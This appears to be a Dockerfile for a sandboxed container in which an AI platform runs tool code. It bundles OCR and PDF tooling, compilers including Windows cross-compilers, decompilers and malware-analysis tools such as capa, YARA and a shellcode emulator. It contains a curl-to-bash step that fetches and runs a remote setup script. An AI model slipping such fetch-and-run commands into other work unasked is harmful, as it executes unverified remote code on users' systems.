# Python sandbox image for running tool / skill code under gVisor.
#
# Ships with the common scientific + graphics stack so the chat's "Run"
# button on matplotlib / numpy / pandas / pygame snippets doesn't fail on
# ModuleNotFoundError. If you need something exotic (e.g. torch), fork
# the image — we intentionally don't pip-install at run time.
#
# Launched by webapp/services/sandboxRunner.js with:
#   --runtime=runsc
#   --network=none|allowlist|bridge  (per tool policy)
#   --read-only
#   --tmpfs /tmp
#   -v <scratch>:/work:ro
#   -v <artifacts>:/artifacts:rw   (user writes here; surfaces in UI)
#   -v <workspace>:/workspace:rw   (optional; file-op skills)
#   -e HTTPS_PROXY, HTTP_PROXY, SANDBOX_EGRESS_TOKEN  (allowlist tier)

# Build stage: Decompyle++ (pycdc decompiles Python bytecode to source, pycdas
# disassembles it) for the decompile and unpack_binary skills. It has no
# release binaries, so it is compiled here at a pinned commit; only the two
# programs are copied into the image below.
FROM debian:bookworm-slim AS pycdc-build
ARG PYCDC_COMMIT=b4289760970dbc399684f1e155ec6d1ea1cc787e
RUN apt-get update && apt-get install -y --no-install-recommends ca-certificates git cmake make g++ python3 \
    && git clone https://github.com/zrax/pycdc.git /src && cd /src && git checkout -q "${PYCDC_COMMIT}" \
    && cmake -DCMAKE_BUILD_TYPE=Release . && make -j"$(nproc)" pycdc pycdas \
    && strip pycdc pycdas

# Build stage: the Go, Rust and .NET releases for the compile_code skill, pinned
# by sha256 and unpacked here so that the archives do not stay in the image.
FROM debian:bookworm-slim AS toolchains
ARG GO_VERSION=1.27.5
ARG GO_SHA256=174b28eaedab04ef98bf14ee72d24122d14f66fcde618c76028b61d9f88fff91
ARG RUST_VERSION=1.101.0
ARG RUST_DATE=2026-12-24
ARG RUST_SHA256=1ca5a637c974ee38f38baf6d2bc697d87dc9c221579982d00b44a179f67a8858
ARG RUST_WINDOWS_SHA256=5ea6ae34ad54afa4a0c1a754777b1158672b4dba4e6f903f50c8e4d4616b306d
ARG DOTNET_VERSION=10.0.405
ARG DOTNET_SHA256=503f51433c556f1e9c7dacfd2f30d0c77fa4a4d0d9fb0d80859255a15f7fd56f
RUN apt-get update && apt-get install -y --no-install-recommends xz-utils && mkdir -p /out/usr/local/bin /out/opt/dotnet
ADD --checksum=sha256:${GO_SHA256} https://go.dev/dl/go${GO_VERSION}.linux-amd64.tar.gz /dl/go.tar.gz
RUN tar -C /out/usr/local -xzf /dl/go.tar.gz && rm -rf /out/usr/local/go/test /out/usr/local/go/doc /out/usr/local/go/api \
    && ln -s /usr/local/go/bin/go /usr/local/go/bin/gofmt /out/usr/local/bin/
ADD --checksum=sha256:${RUST_SHA256} https://static.rust-lang.org/dist/${RUST_DATE}/rust-${RUST_VERSION}-x86_64-unknown-linux-gnu.tar.xz /dl/rust.tar.xz
ADD --checksum=sha256:${RUST_WINDOWS_SHA256} https://static.rust-lang.org/dist/${RUST_DATE}/rust-std-${RUST_VERSION}-x86_64-pc-windows-gnu.tar.xz /dl/rust-win.tar.xz
RUN mkdir /rs && for f in rust rust-win; do tar -C /rs -xJf /dl/$f.tar.xz; done \
    && /rs/rust-${RUST_VERSION}-x86_64-unknown-linux-gnu/install.sh --destdir=/out --prefix=/usr/local --disable-ldconfig \
         --components=rustc,cargo,rust-std-x86_64-unknown-linux-gnu \
    && /rs/rust-std-${RUST_VERSION}-x86_64-pc-windows-gnu/install.sh --destdir=/out --prefix=/usr/local --disable-ldconfig \
    && rm -rf /out/usr/local/share/doc /out/usr/local/share/man
ADD --checksum=sha256:${DOTNET_SHA256} https://builds.dotnet.microsoft.com/dotnet/Sdk/${DOTNET_VERSION}/dotnet-sdk-${DOTNET_VERSION}-linux-x64.tar.gz /dl/dotnet.tar.gz
# dotnet does not start without a home it can write to; the sandbox's is read-only.
RUN tar -C /out/opt/dotnet -xzf /dl/dotnet.tar.gz \
    && printf '%s\n' '#!/bin/sh' '[ -w "$HOME" ] || { HOME=/workspace/.cache/home; export HOME; mkdir -p "$HOME"; }' 'exec /opt/dotnet/dotnet "$@"' > /out/usr/local/bin/dotnet \
    && chmod +x /out/usr/local/bin/dotnet && chmod -R a+rX /out

FROM python:3.12-slim

# SDL runtime + a few native libs pygame and matplotlib need. No dev
# headers — we install pygame from a prebuilt wheel below.
RUN apt-get update && apt-get install -y --no-install-recommends \
        libsdl2-2.0-0 \
        libsdl2-image-2.0-0 \
        libsdl2-mixer-2.0-0 \
        libsdl2-ttf-2.0-0 \
        libfreetype6 \
        libpng16-16 \
        libjpeg62-turbo \
        libopenblas0 \
        fontconfig \
        fonts-dejavu-core \
        # poppler-utils powers pdf2image (pdftoppm) for pdf_to_images, plus
        # pdftotext / pdfinfo as command-line fallbacks. ~8 MB installed.
        poppler-utils \
        # tesseract-ocr (+ eng traineddata) is the engine the ocr_image
        # skill drives via the pytesseract wrapper. Without it the skill
        # returns "pytesseract and/or PIL not installed" and the chat
        # agent loses its only structured OCR path. The webapp container
        # has its own tesseract for upload-time OCR; ocr_image runs
        # inside the sandbox so it needs its own copy.
        tesseract-ocr \
        # libzbar0 is the shared lib pyzbar dlopens for QR/barcode reading
        # (read_email_file scans QR codes in email attachments). Without
        # it `import pyzbar` raises ImportError("Unable to find zbar
        # shared library").
        libzbar0 \
        # WeasyPrint system stack — pango/cairo/harfbuzz/gdk-pixbuf for the
        # html_to_pdf skill. Without these the wheel import-time check
        # fails ("cannot load library 'libgobject-2.0-0'") even though
        # the Python package is present.
        libpango-1.0-0 \
        libpangoft2-1.0-0 \
        libpangocairo-1.0-0 \
        libharfbuzz0b \
        libcairo2 \
        libgdk-pixbuf-2.0-0 \
        shared-mime-info \
        # git + TLS roots for the sandboxed git_clone_shallow skill.
        # Only needed when the model asks to inspect a remote repo; cheap
        # to include unconditionally.
        git \
        ca-certificates \
        # ripgrep (rg) powers the grep_code code-nav skill — much faster than
        # the pure-Python os.walk fallback on large workspaces. ~5 MB.
        ripgrep \
        # curl + gnupg for the NodeSource setup script just below. Removed
        # again before the layer ends so they don't bloat the image.
        curl \
        gnupg \
    # Node 22 LTS via NodeSource. The base image moved to Debian 13 (trixie);
    # when NodeSource has no repo for the running distro its setup script
    # falls through and `apt-get install nodejs` picks Debian's OWN nodejs
    # package, which ships WITHOUT npm — the /opt/sandbox-node layer below
    # then died with `npm: not found` (live-reported 2026-08-16). So: don't
    # let a NodeSource hiccup abort the layer, and install Debian's `npm`
    # whenever the nodejs we ended up with has no npm next to it.
    && (curl -fsSL https://deb.nodesource.com/setup_22.x | bash - || echo "[WARN] NodeSource setup failed; falling back to distro nodejs") \
    && apt-get update && apt-get install -y --no-install-recommends nodejs \
    && (command -v npm >/dev/null 2>&1 || apt-get install -y --no-install-recommends npm) \
    && node --version && npm --version \
    && apt-get purge -y --auto-remove gnupg \
    && rm -rf /var/lib/apt/lists/*

# Non-root user for defense-in-depth (gVisor is already the primary
# boundary). uid 1000 matches what sandboxRunner expects for chmod of
# the /artifacts mount point.
RUN groupadd -r sandbox && useradd -r -g sandbox -u 1000 sandbox \
    && mkdir -p /artifacts && chown sandbox:sandbox /artifacts

# Python stack. Grouped by purpose so image layering stays cache-friendly.
#   core network / parsing — used by scraping / data tools
#   scientific — numeric + tabular work the chat often generates
#   plotting — matplotlib with the Agg backend (headless)
#   imaging — pillow + pygame (+ SDL_VIDEODRIVER=dummy so pygame.display
#             can init in a headless sandbox)
#   symbolic — sympy for algebra / calculus demos
RUN pip install --no-cache-dir \
        requests==2.32.3 \
        beautifulsoup4==4.12.3 \
        lxml==5.3.0 \
        pyyaml==6.0.2 \
        jsonschema==4.23.0 \
        numpy==2.1.3 \
        pandas==2.2.3 \
        scipy==1.14.1 \
        matplotlib==3.9.3 \
        pillow==11.0.0 \
        sympy==1.13.3 \
        pygame==2.6.1 \
        reportlab==4.4.4 \
        python-docx==1.1.2 \
        openpyxl==3.1.5 \
        # PDF read + page count (pure Python) + raster (needs poppler-utils
        # from the apt layer above). markdown + WeasyPrint round out the
        # markdown_to_html / html_to_pdf skills. WeasyPrint depends on the
        # pango/cairo system libs installed above; without them, import
        # weasyprint fails at load time. pydyf is pinned because newer
        # WeasyPrint releases require its matching pydyf API — leaving
        # pydyf unpinned lets pip pull a too-new pydyf (0.12+) whose
        # `transform()` signature WeasyPrint 62 can't call (raises
        # `'super' object has no attribute 'transform'` mid-render).
        pypdf==4.3.1 \
        pdf2image==1.17.0 \
        markdown==3.7 \
        weasyprint==62.3 \
        pydyf==0.10.0 \
        # Python wrapper for the tesseract-ocr binary installed above —
        # used by the ocr_image skill.
        pytesseract==0.3.13 \
        # read_email_file skill uses these: PyPDF2 (legacy name kept for
        # the .pdf path; pypdf above is the renamed version — both are
        # shipped because skill code imports the legacy spelling),
        # extract_msg (Outlook .msg parsing), pyzbar (QR codes in
        # attachment images).
        PyPDF2==3.0.1 \
        extract-msg==0.48.5 \
        pyzbar==0.1.9 \
        # DuckDB backs the spreadsheet_query skill (SQL over csv/xlsx/
        # parquet/json files in the workspace). Pinned to the same version
        # the webapp image ships so in-process and sandboxed runs of the
        # skill behave identically.
        duckdb==1.2.2 \
    && rm -rf /root/.cache

# Audio transcription (faster-whisper, CTranslate2 backend). The small.en
# CT2-format model is pre-downloaded to /opt/whisper-models/small.en/ so
# the sandbox (which runs with network=none for transcribe_audio) can use
# it without a runtime fetch. ~485MB model + ~150MB libs is the cost; the
# transcribe_audio skill points faster-whisper at this local path.
# small.en is a meaningful step up from tiny.en for lyrics / music
# transcription — tiny.en routinely garbled phrases that small.en gets
# right, and CPU transcription of a 5-min song stays under a minute.
#
# ffmpeg is pulled in because faster-whisper / pyav decode arbitrary
# containers (mp3, m4a, ogg, webm) via libav. Without it, only .wav works.
#
# `clear_execstack.py` patches the GNU_STACK PT header to clear the PF_X
# bit on the ctranslate2 native libraries. Modern kernels (5.8+) and
# gVisor reject loading any .so that requests an executable stack, which
# is what ctranslate2's pre-built wheel ships with. Without this patch,
# `import ctranslate2` fails with "cannot enable executable stack as shared
# object requires: Invalid argument". Debian dropped `execstack` from
# repos so we ship our own ELF patcher (~80 lines, stdlib only).
COPY clear_execstack.py /usr/local/bin/clear_execstack.py
RUN apt-get update && apt-get install -y --no-install-recommends \
        ffmpeg \
    && rm -rf /var/lib/apt/lists/* \
    && pip install --no-cache-dir \
        ctranslate2==4.5.0 \
        faster-whisper==1.0.3 \
    && rm -rf /root/.cache \
    && find /usr/local/lib/python3.12/site-packages/ctranslate2 \
            /usr/local/lib/python3.12/site-packages/ctranslate2.libs \
            -name '*.so*' -print0 2>/dev/null \
       | xargs -0 python3 /usr/local/bin/clear_execstack.py \
    && python3 -c "from huggingface_hub import snapshot_download; \
        snapshot_download('Systran/faster-whisper-small.en', \
                          local_dir='/opt/whisper-models/small.en', \
                          local_dir_use_symlinks=False)" \
    && rm -rf /root/.cache /tmp/* \
    && chmod -R a+rX /opt/whisper-models

# DejaVu italic/oblique faces (NOT in fonts-dejavu-core, installed early
# above) so create_pdf renders *italic* spans in a Unicode-capable font
# instead of falling back to Times-Italic (which drops non-Latin glyphs).
# Added as a late layer so the heavy whisper/ctranslate2 layers above stay
# cached on rebuild.
RUN apt-get update && apt-get install -y --no-install-recommends fonts-dejavu-extra \
    && rm -rf /var/lib/apt/lists/*

# yt-dlp baked in so the download_video / convert_youtube_to_mp3 skills don't
# pip-install it on first use (the cold install + dependency resolution was
# what pushed those skills past their sandbox timeout). ffmpeg is already
# installed above (whisper layer) — yt-dlp uses it to merge video+audio into
# mp4 and to extract/transcode mp3. Pinned for reproducible builds, but this
# is the one dep where "latest" is genuinely recommended: YouTube changes
# routinely break older yt-dlp, so bump this when downloads start failing.
# Added as a late layer so the heavy whisper/ctranslate2 layers above stay
# cached on rebuild.
RUN pip install --no-cache-dir yt-dlp==2026.03.17 \
    && python3 -c "import yt_dlp; print('yt-dlp', yt_dlp.version.__version__)"

# JDK for the chat's "Run" button on Java code blocks / .java artifacts.
# default-jdk-headless pulls OpenJDK (javac + java, no GUI/awt libs) — the
# run-code endpoint compiles a single .java file in the writable /tmp tmpfs
# and runs it under gVisor like Python. ~300 MB; headless keeps it lean.
RUN apt-get update && apt-get install -y --no-install-recommends \
        default-jdk-headless \
    && rm -rf /var/lib/apt/lists/* \
    && javac --version && java --version

# Common Node.js packages baked into a shared, read-only module dir so the
# run_node / run_npm skills can `require()` them WITHOUT a slow call-time
# `npm install` into each per-conversation /workspace (the registry fetch +
# dependency resolution added seconds to every run and sometimes tripped the
# sandbox timeout). NODE_PATH (set below) makes them resolvable from scripts
# anywhere, including /workspace, while a script's own /workspace/node_modules
# still takes precedence if the model installs a specific version.
#
# Curated for this sandbox's recurring jobs: npm-package security analysis
# (tar/zip extraction of published tarballs, JS AST parsing/deobfuscation),
# HTTP, and general data/format wrangling. All entries are pure-JS / no native
# build, installed with --ignore-scripts (no postinstall trust needed at build
# time). Added as a late layer so the heavy whisper/JDK layers stay cached.
RUN mkdir -p /opt/sandbox-node && cd /opt/sandbox-node \
    && printf '{"name":"sandbox-node","private":true}\n' > package.json \
    && HOME=/tmp npm install --no-audit --no-fund --ignore-scripts --omit=dev \
        tar cwd tar-stream \
        adm-zip unzipper yauzl pako \
        axios node-fetch form-data \
        acorn acorn-walk @babel/parser @babel/traverse espree esprima escodegen astring \
        cheerio node-html-parser js-yaml fast-xml-parser xml2js csv-parse csv-stringify papaparse ini \
        lodash semver glob minimatch fast-glob uuid nanoid mime-types dayjs date-fns chalk dotenv \
        commander minimist yargs crypto-js jsonwebtoken iconv-lite bytes pretty-bytes \
    && rm -rf /tmp/.npm* /tmp/.npm-cache /root/.npm ~/.npm \
    && chmod -R a+rX /opt/sandbox-node \
    && NODE_PATH=/opt/sandbox-node/node_modules node -e "['tar','cwd','acorn','@babel/parser','cheerio','axios','lodash','semver','js-yaml','adm-zip','uuid','dayjs'].forEach(p=>require(p));console.log('sandbox-node deps OK')"
# Resolve the baked packages from run_node scripts (and the run_npm skip
# check) no matter their cwd. A per-workspace node_modules still wins over
# this for version-specific installs.
ENV NODE_PATH=/opt/sandbox-node/node_modules

# matplotlib headless default — prevents "no display name" errors when
# snippets forget plt.switch_backend('Agg').
ENV MPLBACKEND=Agg
# Matplotlib's config/cache dir — $HOME is read-only in the sandbox
# (/home/sandbox owned by root on this image), so point it at /tmp
# which is a writable tmpfs inside every run.
ENV MPLCONFIGDIR=/tmp/.matplotlib
# pygame without a real X server / Wayland. Lets pygame.display.set_mode()
# succeed so demos can at least run their game loop (and blit to an
# offscreen surface the user can save to /artifacts via pygame.image.save).
ENV SDL_VIDEODRIVER=dummy
ENV SDL_AUDIODRIVER=dummy
# pygame prints a 2-line "Hello from the pygame community" banner on
# import. The run-code harness imports pygame preemptively to install
# its auto-exit hook, so without this every snippet output would start
# with that banner. Official env var for silent import.
ENV PYGAME_HIDE_SUPPORT_PROMPT=hide
ENV XDG_CACHE_HOME=/tmp/.cache
ENV XDG_CONFIG_HOME=/tmp/.config

# HTML→PDF fidelity for the html_to_pdf skill. Added as a late layer so the
# heavy whisper / JDK / node layers above stay cached — the main pip block's
# weasyprint==62.3 pin is deliberately left in place as the historical floor.
#
# WeasyPrint 62.3 predates CSS Color 4, so it silently DROPS every
# `rgb(59 130 246 / .5)`, `hsl(217 91% 60%)` and `oklch(...)` declaration it
# parses — which is most of the colour in modern model-generated HTML. The
# result was a PDF that no longer looked like the page it came from (flat
# black text, no tinted pills/callouts, no accent colours). 69.x parses all
# three natively. pydyf moves in lockstep: WeasyPrint calls its `transform()`
# signature directly, so a mismatched pair raises mid-render.
#
# fonts-liberation2 supplies the metric-compatible Arial / Helvetica / Times
# New Roman / Courier New faces those pages ask for; without them fontconfig
# substituted DejaVu for every stack. (Web fonts named in the HTML are fetched
# at render time — html_to_pdf runs with egress so Google Fonts resolves.)
RUN pip install --no-cache-dir --upgrade weasyprint==69.0 pydyf==0.12.1 \
    && apt-get update && apt-get install -y --no-install-recommends fonts-liberation2 \
    && rm -rf /var/lib/apt/lists/* /root/.cache \
    && python3 -c "import weasyprint; weasyprint.HTML(string='<p style=\"color:oklch(.55 .22 264)\">ok</p>').write_pdf('/tmp/_t.pdf'); print('weasyprint', weasyprint.__version__, 'OK')"

# Full Tesseract language coverage for the ocr_image skill. The base
# tesseract-ocr package ships only eng+osd, so any non-English OCR request
# (language='spa', 'deu', 'jpn', ...) failed with "language pack not
# installed". tesseract-ocr-all pulls all ~160 Debian language/script packs
# (~686 MB) — a late layer so the heavy layers above stay cached.
RUN apt-get update && apt-get install -y --no-install-recommends tesseract-ocr-all \
    && rm -rf /var/lib/apt/lists/* \
    && tesseract --list-langs | tail -n +2 | wc -l | xargs -I{} echo "[tesseract] {} languages installed"

# Packet-capture / network-forensics parsing for run_python. This is a
# security-analysis platform; a .pcap / .pcapng upload (malware C2 traffic,
# incident response) is a first-class input, but the base image shipped no
# pcap parser at all — so the model wrote `import dpkt`, hit ModuleNotFoundError,
# and (because a same-script `pip install` is not importable without an
# invalidate_caches() the model rarely writes) rewrote its analysis script in a
# loop until the guard clamped it (live-observed 2026-08-13). dpkt is pure
# Python (no libpcap/tshark needed to READ a capture), handles both classic
# pcap and pcapng, and works headless — kept as a late layer so the heavy
# whisper/JDK/node/weasyprint layers stay cached.
#
# scapy is deliberately NOT installed: importing it (even `from scapy.utils
# import rdpcap`, not just `scapy.all`) eagerly enumerates network interfaces
# via rtnetlink, which crashes under gVisor's netlink emulation with
# `KeyError: 'scope'` — verified in the live sandbox. A preinstalled library
# that crashes on import would just send the model back into the same loop, so
# dpkt (which needs no interfaces — the sandbox has no live network anyway) is
# the one we ship and advertise.
RUN pip install --no-cache-dir \
        dpkt==1.9.8 \
    && rm -rf /root/.cache \
    && python3 -c "import dpkt; print('dpkt', dpkt.__version__, 'OK')"

# Windows event logs (.evtx) are a first-class DFIR input like pcaps. Without a
# parser in the image the model web-searched for one, pip-installed inside the
# script (not importable in the same run) and looped (live, 2026-09-13).
# `evtx` = pyevtx-rs, a fast Rust parser yielding JSON/XML per record;
# `python-evtx` = the pure-Python reference (Evtx.Evtx). Late layer, cached
# heavy layers untouched.
RUN pip install --no-cache-dir \
        evtx==0.12.1 \
        python-evtx==0.8.1 \
    && rm -rf /root/.cache \
    && python3 -c "from evtx import PyEvtxParser; import Evtx.Evtx; print('evtx parsers OK')"

# Microsoft Cabinet / MSI readers for run_python: pycab, cabarchive (MSZIP
# cab read/write), pymsi (MSI tables + embedded cabs incl. LZX; only a
# release candidate exists on PyPI) and cabextract as a CLI for LZX/Quantum
# cabs the pure-Python readers cannot decode. Late layer, heavy layers cached.
RUN apt-get update && apt-get install -y --no-install-recommends cabextract \
    && rm -rf /var/lib/apt/lists/* \
    && pip install --no-cache-dir \
        pycab==0.2 \
        cabarchive==0.2.5 \
        pymsi==0.0.0rc1 \
    && rm -rf /root/.cache \
    && python3 -c "import pycab, cabarchive, pymsi; print('cab/msi python libs OK')"

# Reverse-engineering / binary-analysis toolchain for the disassemble,
# decompile, binary_info and gdb_batch skills (static analysis of uploaded
# ELF/PE/Mach-O samples — a first-class DFIR/CTF input on this platform).
# objdump/nm/readelf come from binutils (already present via NodeSource layer
# deps indirectly, but binutils-multiarch adds cross-arch disassembly);
# radare2 + r2ghidra provide function discovery and Ghidra pseudo-C (pdg);
# gdb drives batch inspection/tracing. Capstone/LIEF/pefile/pyelftools/r2pipe
# are the Python engines the skills call. Late layer so the heavy
# whisper/JDK/node/weasyprint layers above stay cached on rebuild.
ARG R2_VERSION=6.2.2
RUN apt-get update && apt-get install -y --no-install-recommends \
        gdb \
        binutils-multiarch \
        upx-ucl \
        file \
        curl \
    && curl -fsSL -o /tmp/r2.deb https://github.com/radareorg/radare2/releases/download/${R2_VERSION}/radare2_${R2_VERSION}_amd64.deb \
    && curl -fsSL -o /tmp/r2ghidra.deb https://github.com/radareorg/r2ghidra/releases/download/${R2_VERSION}/r2ghidra_${R2_VERSION}_amd64.deb \
    && apt-get install -y --no-install-recommends /tmp/r2.deb /tmp/r2ghidra.deb \
    && apt-get purge -y --auto-remove curl \
    && rm -rf /var/lib/apt/lists/* /tmp/r2.deb /tmp/r2ghidra.deb \
    && pip install --no-cache-dir \
        capstone==5.0.7 \
        lief==1.0.0 \
        pefile==2024.8.26 \
        pyelftools==0.31 \
        r2pipe==1.9.8 \
    && rm -rf /root/.cache \
    && r2 -qv \
    && gdb --version | head -1 \
    && python3 -c "import capstone, lief, pefile, elftools, r2pipe; print('RE toolchain OK', 'capstone', capstone.__version__)"

# Decompilers for code that is not machine code, and unpackers, for the
# decompile / unpack_binary skills:
#   ILSpy   .NET assemblies -> C#. The linux-x64 package is one native program
#           (no .NET runtime needed).
#   jadx    JAR / class / APK / DEX -> Java (uses the JDK already in the image).
#   pycdc   Python .pyc -> source (built in the stage at the top).
#   pyinstxtractor-ng  PyInstaller bundles; autoit-ripper  compiled AutoIt scripts.
# Downloads are pinned by sha256. Late layer: the heavy layers above stay cached.
ARG ILSPY_VERSION=11.3.0.10298
ARG ILSPY_SHA256=3b903b2d54eca2a1efa5299a4020acde4908edafd8a3162beb90e822f135fc03
ARG JADX_VERSION=1.5.7
ARG JADX_SHA256=1755e4242ade71a077438723689f404079592ec7764a3a0572f98fef94ebcbf3
ADD --checksum=sha256:${ILSPY_SHA256} https://api.nuget.org/v3-flatcontainer/ilspycmd.linux-x64/${ILSPY_VERSION}/ilspycmd.linux-x64.${ILSPY_VERSION}.nupkg /tmp/ilspycmd.nupkg
ADD --checksum=sha256:${JADX_SHA256} https://github.com/skylot/jadx/releases/download/v${JADX_VERSION}/jadx-${JADX_VERSION}.zip /tmp/jadx.zip
COPY --from=pycdc-build /src/pycdc /src/pycdas /usr/local/bin/
ENV DOTNET_SYSTEM_GLOBALIZATION_INVARIANT=1
RUN python3 -c "import zipfile; z=zipfile.ZipFile('/tmp/ilspycmd.nupkg'); open('/usr/local/bin/ilspycmd','wb').write(z.read('tools/any/linux-x64/ilspycmd'))" \
    && chmod 755 /usr/local/bin/ilspycmd \
    && mkdir -p /opt/jadx && python3 -c "import zipfile; zipfile.ZipFile('/tmp/jadx.zip').extractall('/opt/jadx')" \
    && chmod 755 /opt/jadx/bin/jadx && ln -s /opt/jadx/bin/jadx /usr/local/bin/jadx \
    && rm -f /tmp/ilspycmd.nupkg /tmp/jadx.zip \
    && pip install --no-cache-dir pyinstxtractor-ng==2026.7.3 autoit-ripper==1.2.0 \
    && rm -rf /root/.cache \
    && ilspycmd --version | head -1 && jadx --version \
    && python3 -c "import autoit_ripper, xdis; print('unpackers OK')" \
    && (pycdc --help 2>&1 | head -1)

# Compilers and build tools, for the compile_code skill and for scripts that
# call gcc / make / go / cargo themselves:
#   C, C++, assembly   gcc and clang; -m32 for 32-bit Linux; mingw-w64 for
#                      Windows programs; make, cmake, ninja, meson, autotools,
#                      patch, quilt; headers of the libraries small programs use
#   Go, Rust, C#       official releases (the toolchains stage at the top)
#   TypeScript         tsc (Java is in the image already)
# gcc-multilib itself conflicts with other cross compilers, so the versioned
# package is used and the one link it would add is made here.
# Caches go to the workspace: HOME is read-only and /tmp holds 64 MB.
RUN apt-get update && apt-get install -y --no-install-recommends \
        build-essential gcc-14-multilib g++-14-multilib clang lld nasm \
        gcc-mingw-w64-x86-64-posix g++-mingw-w64-x86-64-posix \
        gcc-mingw-w64-i686-posix g++-mingw-w64-i686-posix \
        cmake ninja-build autoconf automake libtool pkg-config bison flex gettext \
        patch quilt bc rsync xz-utils curl wget zip unzip jq \
        libssl-dev zlib1g-dev libcurl4-openssl-dev libsqlite3-dev libncurses-dev \
        libreadline-dev libpcap-dev libpam0g-dev \
    && rm -rf /var/lib/apt/lists/* \
    && { [ -e /usr/include/asm ] || ln -s x86_64-linux-gnu/asm /usr/include/asm; } \
    && pip install --no-cache-dir meson && rm -rf /root/.cache
COPY --from=toolchains /out/ /
RUN mkdir -p /opt/typescript && cd /opt/typescript && printf '{"private":true}\n' > package.json \
    && HOME=/tmp npm install --no-audit --no-fund --ignore-scripts typescript @types/node \
    && rm -rf /tmp/.npm* && chmod -R a+rX /opt/typescript \
    && ln -s /opt/typescript/node_modules/.bin/tsc /usr/local/bin/tsc
ENV GOCACHE=/workspace/.cache/go-build GOPATH=/workspace/.cache/go GOTOOLCHAIN=local GOFLAGS=-buildvcs=false \
    CARGO_HOME=/workspace/.cache/cargo \
    DOTNET_CLI_HOME=/workspace/.cache/dotnet NUGET_PACKAGES=/workspace/.cache/nuget \
    DOTNET_NOLOGO=1 DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1 DOTNET_GENERATE_ASPNET_CERTIFICATE=false
RUN for c in "gcc --version" "clang --version" "x86_64-w64-mingw32-gcc --version" "i686-w64-mingw32-g++ --version" "nasm -v" \
             "make --version" "cmake --version" "ninja --version" "meson --version" "patch --version" \
             "go version" "rustc --version" "cargo --version" "tsc --version"; do $c | head -1; done \
    && DOTNET_CLI_HOME=/tmp dotnet --version && rm -rf /tmp/.dotnet

# Building web pages, apps and games, for the build_web_app and code_libraries
# skills, in the order they change least:
#   Python   web frameworks, charts, graphics, documents, linters (requirements.txt)
#   npm      about 215 front-end libraries with Vite, in /opt/msweb. Types, source
#            maps and documentation are left out: nothing here reads them.
# To update them: change the names in msweb/node/package.json, then in that folder
# npm install --package-lock-only --ignore-scripts --legacy-peer-deps
RUN apt-get update && apt-get install -y --no-install-recommends \
        graphviz libegl1 libgl1 fonts-noto-color-emoji \
    && rm -rf /var/lib/apt/lists/*
COPY msweb/requirements.txt /tmp/requirements.txt
RUN pip install --no-cache-dir --no-deps -r /tmp/requirements.txt && pip check \
    && rm -rf /root/.cache /tmp/requirements.txt
COPY msweb/node/package.json msweb/node/package-lock.json /opt/msweb/
RUN cd /opt/msweb && HOME=/tmp npm_config_cache=/tmp/npm npm ci --no-audit --no-fund --ignore-scripts --legacy-peer-deps --maxsockets 12 --fetch-retries 6 --loglevel=error \
    && find node_modules -type f \( -name '*.map' -o -name '*.d.ts' -o -name '*.d.mts' -o -name '*.d.cts' -o -iname 'readme*' -o -iname 'changelog*' -o -name '*.flow' \) -delete \
    && rm -rf /tmp/npm /tmp/.npm && chmod -R a+rX /opt/msweb \
    && MSWEB=1 node -e "['vite','three','react','tailwindcss3','sass'].forEach(p=>require.resolve('/opt/msweb/node_modules/'+p+'/package.json'));console.log('front-end libraries OK')"

# Reading text in pictures (the ocr_image skill and the chat's upload step, both
# through msocr below): RapidOCR with the PP-OCRv6 models, which sit inside the
# wheel, so nothing is fetched when it runs. It reads handwriting and photos of
# paper, where Tesseract returns noise; Tesseract stays for other scripts.
# --no-deps: numpy, OpenCV, Pillow, Shapely and onnxruntime are already here and
# must not move.
RUN pip install --no-cache-dir --no-deps rapidocr==3.10.1 pyclipper==1.4.0 omegaconf==2.4.0 colorlog==6.12.0 \
    && python3 -c "import rapidocr, os; d=os.path.join(os.path.dirname(rapidocr.__file__),'models'); f=sorted(os.listdir(d)); print('rapidocr', f); assert any('det' in x for x in f) and any('rec' in x for x in f)"

# ---------------------------------------------------------------------------
# Malware-analysis tools, each in its own environment so that their pinned
# dependencies never touch the packages above (2027-01):
#   /opt/flare      capa (capabilities + the code that has them), FLOSS (stack
#                   and decoded strings), YARA with the YARA Forge core rules
#   /opt/speakeasy  Speakeasy: Windows user-mode emulation of programs and shellcode
#   /opt/retools    uncompyle6 / decompyle3 (Python <= 3.8 bytecode),
#                   XLMMacroDeobfuscator (Excel 4.0 macros)
#   /opt/de4dot     .NET de-obfuscator, built from a pinned commit
#   /opt/msre-java  ASM + the string-decryption harness compiled further down
# Archives are pinned by tag and sha256.
RUN python3 -m venv /opt/flare \
    && /opt/flare/bin/pip install --no-cache-dir flare-capa==10.0.0 flare-floss==3.2.0 yara-python==4.5.4 \
    && mkdir -p /opt/flare/share /tmp/fl && cd /tmp/fl \
    && curl -fsSL -o rules.zip https://github.com/mandiant/capa-rules/archive/refs/tags/v10.0.0.zip \
    && echo "c27974b03020dd563125b40b20d26eeaee13a5cc5c0c2be1d1a7ee57098cbd2f  rules.zip" | sha256sum -c - \
    && curl -fsSL -o capa.zip https://github.com/mandiant/capa/archive/refs/tags/v10.0.0.zip \
    && echo "42581a1c3be20852886e55114c2241d27840a6006b44ff548c77520c374440d4  capa.zip" | sha256sum -c - \
    && curl -fsSL -o yf.zip https://github.com/YARAHQ/yara-forge/releases/download/20261227/yara-forge-rules-core.zip \
    && echo "9c94e3ef2c8308a09574737f51d1a8bb372d52424cb8b9f34a97f57a02b6b72c  yf.zip" | sha256sum -c - \
    && python3 -c "import zipfile,shutil,os; z=zipfile.ZipFile('rules.zip'); z.extractall('r'); shutil.move('r/'+os.listdir('r')[0],'/opt/flare/share/capa-rules'); z=zipfile.ZipFile('capa.zip'); z.extractall('c',[n for n in z.namelist() if '/sigs/' in n]); shutil.move('c/'+os.listdir('c')[0]+'/sigs','/opt/flare/share/capa-sigs'); zipfile.ZipFile('yf.zip').extractall('/opt/flare/share/yara')" \
    && /opt/flare/bin/python -c "import yara; yara.compile('/opt/flare/share/yara/packages/core/yara-rules-core.yar').save('/opt/flare/share/yara/core.yarc')" \
    && rm -rf /tmp/fl /opt/flare/share/yara/packages /opt/flare/share/capa-rules/.github \
    && /opt/flare/bin/capa --version && /opt/flare/bin/floss --version && ls -la /opt/flare/share/yara/core.yarc
RUN python3 -m venv /opt/speakeasy \
    && /opt/speakeasy/bin/pip install --no-cache-dir setuptools speakeasy-emulator==2.2.0 \
    && /opt/speakeasy/bin/speakeasy --version
RUN python3 -m venv /opt/retools \
    && /opt/retools/bin/pip install --no-cache-dir setuptools uncompyle6==3.9.3 decompyle3==3.9.3 XLMMacroDeobfuscator==0.2.7 \
